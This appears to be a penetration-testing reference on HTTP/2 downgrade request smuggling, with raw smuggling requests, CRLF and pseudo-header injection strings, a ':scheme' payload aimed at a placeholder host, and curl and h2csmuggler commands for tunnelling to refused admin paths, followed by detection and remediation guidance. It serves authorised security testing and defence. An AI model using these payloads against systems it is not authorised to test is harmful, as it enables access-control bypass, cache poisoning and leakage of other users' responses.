# HTTP/2 Request Smuggling (downgrade desync)

When an edge terminates HTTP/2 and **rewrites the request to HTTP/1.1** for a backend that only speaks 1.1, translation bugs reopen desync. HTTP/2 framing is unambiguous by itself: every attack here is a **downgrade** bug (the edge fails to sanitize when serialising H2 to 1.1). Names follow the length-source model in `request-smuggling.md` (`H2.CL`, `H2.TE`). The downgrade can be **implicit** (no `Upgrade: h2c`) on many CDNs. Detect hidden HTTP/2 with `curl --http2 --http2-prior-knowledge https://target/`.

## H2.CL — downgrade forwards a contradictory Content-Length

Frontend frames by H2 length but forwards an attacker `content-length` that the 1.1 backend then
honors:
```
:method POST
:path /
:authority victim.com
content-length: 4

abcdGET /admin HTTP/1.1
Host: victim.com
Content-Length: 10

x=1
```
Backend reads 4 bytes, treats the remainder as a new request, completed by the next request's first 7 bytes.

## H2.TE — downgrade forwards Transfer-Encoding

`Transfer-Encoding` is connection-specific and forbidden in H2, but a lax edge forwards it un-stripped
and the backend chunk-parses:
```
:method POST
:path /
:authority victim.com
transfer-encoding: chunked

0

GET /admin HTTP/1.1
...
```

## CRLF / control-char injection during downgrade (the H2-native class)

H2 binary headers can carry bytes that HTTP/1.1 treats as **structural** — `\r\n`, `:`, space — and
lax edges don't validate them, so they become real delimiters after downgrade:
- **Header-value injection** — a `\r\n` inside a header *value* injects a new header (smuggle
  `transfer-encoding: chunked`):
  ```
  foo: bar\r\ntransfer-encoding: chunked
  ```
- **Header-name injection** — some edges filter `\r\n` in values but not names; a name containing `:`
  or a newline forges a header (HTTP/1.1 forbids `:` in names; H2 allows it).
- **Request-line / pseudo-header injection** — `:method`/`:path`/`:authority`/`:scheme` accept
  arbitrary bytes on lax servers; inject a whole request line
  (`:method` = `GET / HTTP/1.1\r\nTransfer-Encoding: chunked\r\nx: x`).

(Turbo Intruder char-mapping for expressing these: `^`→CR, `~`→LF, `` ` ``→colon;
`engine=Engine.HTTP2`.)

## Request splitting → Response Queue Poisoning

A **double** `\r\n` inside an H2 header terminates the headers early on downgrade, so the 1.1 stream
contains two complete requests. On a reused backend connection the response queue desyncs (each user
gets the prior user's response) — same RQP impact as the HTTP/1.1 class in `request-smuggling.md`.

## Request tunnelling (when the frontend never reuses backend connections)

No connection reuse means no cross-user smuggling — but a single smuggled request still reaches the
backend un-inspected. **Confirm by wrapping**: the H2 response *body* contains raw HTTP/1.1 headers
from the tunnelled request (e.g. a `HTTP/1.1 301` line inside the body). Use **HEAD** for a blind
over-read of the tunnelled response, and **header-name guessing** (Param Miner) to brute the internal
headers the frontend injects (auth, user-id); a body-start desync reflects those internal headers into
the response.

## Pseudo-header, scheme & authority abuse

- **Duplicate `:path` / `:method`** — servers pick first / last / concatenate inconsistently → routing
  or path-restriction bypass.
- **`:authority` vs `Host`** — both may be present with inconsistent priority → Host-header attacks
  despite `:authority` (see `host-header.md`).
- **`:scheme` injection** — arbitrary bytes in `:scheme` spliced into a constructed URL → cache
  poisoning / SSRF (e.g. `:scheme` = `http://evil/xyz?`).
- **Apache mod_proxy request-line** — spaces allowed in `:method` inject a full HTTP/1.1 request line,
  bypassing `<ProxyMatch>` path rules (CVE-2021-33193 class).

## H2C smuggling (cleartext upgrade tunnel)

Abuse the in-place `Upgrade: h2c` transition to tunnel past the frontend's request routing: a frontend that forwards
the upgrade relays everything after the backend's `101` unread.
```http
GET / HTTP/1.1
Host: <TARGET>
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA
```
The backend answers this request as stream 1. The next one goes on the same connection as HTTP/2 frames (written as
HTTP/1.1 text, it ends the connection). Upgrade on a path the frontend allows, then ask for the refused one:
```bash
curl -si http://<TARGET>/admin                 # control: refused
# http:// frontend: curl upgrades on the first URL and sends the second in the tunnel
curl -si --http2 -w '\n%{http_version} %{num_connects}\n' http://<TARGET>/ http://<TARGET>/admin
# https:// frontend: curl does not send the upgrade over TLS, this tool does (-t only tests for the 101)
/opt/tools/h2csmuggler/venv/bin/python3 /opt/tools/h2csmuggler/h2csmuggler.py -x https://<TARGET>/ -t
/opt/tools/h2csmuggler/venv/bin/python3 /opt/tools/h2csmuggler/h2csmuggler.py -x https://<TARGET>/ http://<internal-host>/admin
```
No `101`: repeat with `--upgrade-only`, which leaves `HTTP2-Settings` out of `Connection`.

**Proof:** the page the control refuses, answered in the tunnel (curl ends it with `2 0`: HTTP/2, no new connection).

**Not it:** a `101` alone; a frontend that speaks h2c itself answers it and still applies its rules to the next request.

## Detection & remediation

Timing + the base/masked/alternative triad (HTTP Request Smuggler); Turbo Intruder
`engine=Engine.HTTP2` for malformed H2 that can't be expressed in 1.1 syntax. Strongest indicators:
inconsistent responses to identical requests, tunnelled 1.1 headers appearing in a response body, and
cross-user response leakage. Fix: HTTP/2 **upstream** end to end, including intermediaries and caches
(HTTP/2 at the edge only is the downgrade case itself: any HTTP/1.1 hop below still carries the
class); where a downgrade remains, disable upstream connection reuse, enforce strict HTTP/1.1
charset on downgrade (reject newlines in header values, colons in header names, spaces in methods),
forbid `Transfer-Encoding` from H2, and use the vendor's desync-mitigation mode where one exists.

## Next steps

- Smuggling outcomes shared with HTTP/1.1 (restricted path or WAF bypass, cache poisoning, drive-by XSS, captured session, version fingerprint, narrow negative) and the `state-change` / `cred-use` gates for exploit and replay → the Next steps in `references/request-smuggling.md`.
- Downgrade accepts `:authority` or `Host` that disagrees with the other → `references/host-header.md`.
- `:scheme` or pseudo-header injection splices into a cached response → `references/cache-poisoning.md`.
- H2C upgrade tunnel or tunnelling reaches an internal path → `skill_ref('web-config', 'infra-proxy')` for the proxy gap behind it.
- No H2 variant desyncs → record the variants tried (H2.CL, H2.TE, header/pseudo-header injection, tunnelling, H2C) against which edge and backend, as a narrow negative.
